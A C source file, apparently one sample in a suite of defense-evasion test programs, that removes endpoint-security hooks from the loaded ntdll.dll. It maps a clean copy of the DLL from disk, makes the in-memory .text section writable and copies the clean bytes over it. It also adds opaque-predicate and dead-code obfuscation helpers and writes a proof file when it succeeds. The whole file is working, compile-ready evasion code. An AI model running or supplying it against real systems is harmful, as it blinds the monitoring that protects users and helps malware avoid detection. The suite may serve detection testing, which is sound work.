/* VAST_BUILD_FLAGS: -fno-ident -s */
// SAMPLE: g3_11 | User-Mode API Unhooking via Clean ntdll Mapping | Group: API & Hook Evasion
//
// Description:
//   EDR products commonly monitor process activity by installing inline hooks
//   (5-byte jmp instructions) into user-mode system call stubs inside ntdll.dll.
//   This sample circumvents active hooks by mapping a pristine copy of ntdll.dll
//   from disk (C:\Windows\System32\ntdll.dll) using CreateFileMappingA with SEC_IMAGE.
//   It locates the .text section of the in-memory hooked ntdll, changes its memory
//   protection to PAGE_EXECUTE_READWRITE via VirtualProtect, and overwrites the hooked
//   .text bytes with original unhooked bytes from the clean mapping.
//   After restoring original memory protection, all EDR hooks are neutralized.
//
// C1 Verification Rule:
//   Proof file is written after the unhooking operation successfully restores the .text section.
//
// Compile (MinGW-w64):
//   x86_64-w64-mingw32-gcc -O2 -o g3_11_unhook_known_dlls.exe g3_11_unhook_known_dlls.c

#include "../shared/c1_proof.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define SAMPLE_ID      "g3_11_unhook_known_dlls"
#define TECHNIQUE_NAME "KnownDllsUnhooking"

// Restores in-memory ntdll.dll .text section from a pristine disk mapping (Perun's Fart)
#ifndef C1_OP_VOLATILE
#define C1_OP_VOLATILE
/* Operator helper: opaque predicates.  Both read a volatile object, so the
   compiler must emit the load and cannot fold the branch away. */
static volatile unsigned int c1_vz = 0u;
static volatile unsigned int c1_vz2 = 0u;
#ifndef C1_OP_DEAD
#define C1_OP_DEAD
/* Operator helper: opaque-false guard payload.  Never executed, but the
   compiler cannot prove it, so the block survives -O2. */
static volatile unsigned int c1_vzd = 0u;
static __attribute__((noinline)) void c1_dead(void)
{
    unsigned int k = c1_vzd;
    c1_vzd = k + 0x9E3779B9u;
}
#endif

static __attribute__((noinline)) int c1_opq(void)      { return (int)(c1_vz) + 1; }
static __attribute__((noinline)) int c1_opq_false(void) { return (int)(c1_vz2) - (int)(c1_vz2); }
#endif

static int UnhookNtdll(void) {
    HMODULE hInMemoryNtdll = GetModuleHandleA("ntdll.dll");
    if (!hInMemoryNtdll) {
        fprintf(stderr, "[-] GetModuleHandleA(ntdll.dll) failed\n");
        return 0;
    }

    char sysDir[MAX_PATH];
    if (!(!GetSystemDirectoryA(sysDir, MAX_PATH))) { c1_dead(); } else {
{
        fprintf(stderr, "[-] GetSystemDirectoryA failed: %lu\n", GetLastError());
        return 0;
    }
}

    char ntdllPath[MAX_PATH];
    snprintf(ntdllPath, sizeof(ntdllPath), "%s\\ntdll.dll", sysDir);
    printf("[*] Opening pristine disk image: %s\n", ntdllPath);

    HANDLE hFile = CreateFileA(
        ntdllPath,
        GENERIC_READ,
        FILE_SHARE_READ,
        NULL,
        OPEN_EXISTING,
        0,
        NULL
    );
    if (hFile == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[-] CreateFileA failed on %s: %lu\n", ntdllPath, GetLastError());
        return 0;
    }

    HANDLE hMapping = CreateFileMappingA(hFile, NULL, PAGE_READONLY | SEC_IMAGE, 0, 0, NULL);
    if (!hMapping) {
        fprintf(stderr, "[-] CreateFileMappingA failed: %lu\n", GetLastError());
        CloseHandle(hFile);
        return 0;
    }

    LPVOID pCleanNtdll = MapViewOfFile(hMapping, FILE_MAP_READ, 0, 0, 0);
    if (!pCleanNtdll) {
        fprintf(stderr, "[-] MapViewOfFile failed: %lu\n", GetLastError());
        CloseHandle(hMapping);
        CloseHandle(hFile);
        return 0;
    }
    printf("[+] Clean ntdll mapped at: 0x%p (In-Memory ntdll at: 0x%p)\n", pCleanNtdll, hInMemoryNtdll);

    // Parse PE headers of in-memory ntdll
    PIMAGE_DOS_HEADER pDosHdr = (PIMAGE_DOS_HEADER)hInMemoryNtdll;
    PIMAGE_NT_HEADERS pNtHdrs = (PIMAGE_NT_HEADERS)((BYTE*)hInMemoryNtdll + pDosHdr->e_lfanew);

    int unhooked = 0;
    PIMAGE_SECTION_HEADER pSec = (PIMAGE_SECTION_HEADER)((BYTE*)&pNtHdrs->OptionalHeader + pNtHdrs->FileHeader.SizeOfOptionalHeader);

    for (WORD i = 0; i < pNtHdrs->FileHeader.NumberOfSections; i++, pSec++) {
        if (strcmp((char*)pSec->Name, ".text") == 0) {
            LPVOID pTargetText = (BYTE*)hInMemoryNtdll + pSec->VirtualAddress;
            LPVOID pCleanText  = (BYTE*)pCleanNtdll + pSec->VirtualAddress;
            SIZE_T textSize    = pSec->Misc.VirtualSize;

            printf("[*] Found .text section: VA=0x%08lX, Size=%lu bytes\n", pSec->VirtualAddress, (unsigned long)textSize);

            DWORD oldProtect = 0;
            if (!VirtualProtect(pTargetText, textSize, PAGE_EXECUTE_READWRITE, &oldProtect)) {
                fprintf(stderr, "[-] VirtualProtect PAGE_EXECUTE_READWRITE failed: %lu\n", GetLastError());
                break;
            }

            // Restore pristine .text bytes, effectively overwriting all inline hooks
            memcpy(pTargetText, pCleanText, textSize);

            VirtualProtect(pTargetText, textSize, oldProtect, &oldProtect);
            FlushInstructionCache(GetCurrentProcess(), pTargetText, textSize);

            printf("[+] Successfully restored .text section of in-memory ntdll.dll!\n");
            unhooked = (1 + (int)c1_vz);
            break;
        }
    }

    UnmapViewOfFile(pCleanNtdll);
    CloseHandle(hMapping);
    CloseHandle(hFile);
    return unhooked;
}

int main(void) {
    printf("[*] Starting %s (%s)...\n", SAMPLE_ID, TECHNIQUE_NAME);

    // 1. Perform API unhooking routine
    if (!UnhookNtdll()) {
        fprintf(stderr, "[-] API unhooking routine failed\n");
        return EXIT_FAILURE;
    }

    // 2. Write C1 verification proof following successful unhooking
    int rc = write_c1_proof(SAMPLE_ID, TECHNIQUE_NAME);
    if (rc != 0) {
        fprintf(stderr, "[-] write_c1_proof failed: %d\n", rc);
        return EXIT_FAILURE;
    }

    printf("[+] API unhooking completed and C1 proof verified.\n");
    return EXIT_SUCCESS;
}
